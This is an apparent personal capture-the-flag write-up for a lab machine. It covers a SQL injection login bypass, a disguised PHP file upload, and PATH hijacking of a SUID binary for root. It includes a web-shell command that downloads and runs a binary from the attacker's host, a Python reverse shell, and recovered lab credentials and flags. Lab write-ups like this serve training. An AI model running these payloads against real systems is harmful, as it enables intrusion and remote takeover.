# Enumeration

| Property              | Value         |
| --------------------- | ------------- |
| IP                    | 10.10.10.185  |
| OS family             |               |
| Ports                 | 22,80         |
| Domain                |               |
| Hostname              |               |
| Web server            | Apache/2.4.29 |
| Web server language   | PHP           |
| Web server frameworks | Jetty 12.0.22 |

## Foothold
Initial enumeration
- Interesting ports:

HTTP
- Found random strings: 4d61676963 and 236d7796
- dirs
	- /upload.php
	- /login.php
	- /index.php
	- /login.php
- Tried to login and got a Jetty 12.0.22 error from the "Stapler" servlet saying "No valid crumb was included in the request" -> could be from Burp though...
- Standard `admin' OR 1=1 -- ` username gets a login -> use Burp to get the login in browser
- Box name implies we might have to do something with PHP magic methods
- Filename upload bypass: try `.php.png` and `.png.php` with PNG magic bytes at the start
	- Seems to be for Apache 2.4.29
	- `revymagic.php.png` upload seems successful, but actually isn't -> better to try taking a real png

Commands
```bash
# Upload bro.php.png
nc -lvnp 443
curl 'http://10.10.10.185/images/uploads/bro.php.png?cmd=wget+http%3A%2F%2F10.10.14.4%2Frevy.elf+-O+%2Ftmp%2Frevy.elf%3B+chmod+%2Bx+%2Ftmp%2Frevy.elf%3B+%2Ftmp%2Frevy.elf'
```
## Privilege escalation

| Property       | Value              |
| -------------- | ------------------ |
| Internal ports | 3306, 53, 631      |
| Processes      |                    |
| Architecture   | x86_64             |
| Kernel version | 5.3.0-42-generic   |
| OS name        | Ubuntu 18.04.4 LTS |
| Mounts         |                    |

Logged in as `www-data`
- Found MySQL running inside, as well as DNS and port 631 (Internet Printing Protocol)
- Get `theseus` user password from the database

Logged in as `theseus`
- `find / -perm -u=s -type f 2>/dev/null` finds uncommon SUID binary `sysinfo`
- `/bin/sysinfo` exploitation
	- `strings /bin/sysinfo` finds that it calls `lshw` and `fdisk` -> check GTFOBins, but didn't find anything
	- The calls don't use the binaries' full path, but just `lshw` and `fdisk` -> could overwrite PATH and write a custom binary
		- Original PATH: `/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games` -> can remove /sbin
		-  New PATH: `PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/bin:/usr/games:/usr/local/games:/tmp`
	- Custom `/tmp/fdisk` writes to /tmp/test.txt -> confirms it's run as `root`
	- Put reverse shell in `/tmp/fdisk` and run `sysinfo` with the modified `PATH`

IPP (port 631)
- Relevant software/users could be `hplip` and `cups`

Commands
```bash
# As www-data
cat db.php5  # Find theseus:iamkingtheseus for database "Magic"
mysqlshow --user theseus --password Magic  # Found mysqlshow and mysqldump by searching for sql-related binarise after noticing `mysql` wasn't available
# mysqlshow found table "login" and columns "username", "password"
mysqldump --opt Magic --user theseus --password  # Finds admin:Th3s3usW4sK1ng

```

# Data
Users

| Username | Password         | Hash | Email | Comments |
| -------- | ---------------- | ---- | ----- | -------- |
| theseus  | `Th3s3usW4sK1ng` |      |       |          |
|          |                  |      |       |          |
|          |                  |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
echo "python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"10.10.14.4\",80));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/sh\")'" > /tmp/fdisk
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/bin:/usr/games:/usr/local/games:/tmp
sysinfo
```

# Flags

| user.txt | c91c01bb52fa8adf6802f008a4a91ec4 |
| -------- | -------------------------------- |
| root.txt | 47b9972f690ef0267a8434bdd3893491 |
# Lessons learned
Misc
- Use both `sspl` and `ddgr` or Google to search for vulns or exploits
- Calls to a binary without using the full path are often vulnerable -> path hijacking
	- Find other calls from a vulnerable binary with `strings`, `strace`, `ltrace`
- Maybe TODO: Update `tldr` page for `mysqldump` and `mysqlshow`
- TODO
	- Create whitelist of SUID binaries so you can find uncommon ones -> maybe check Linpeas
	- Define when to start using linpeas on a box
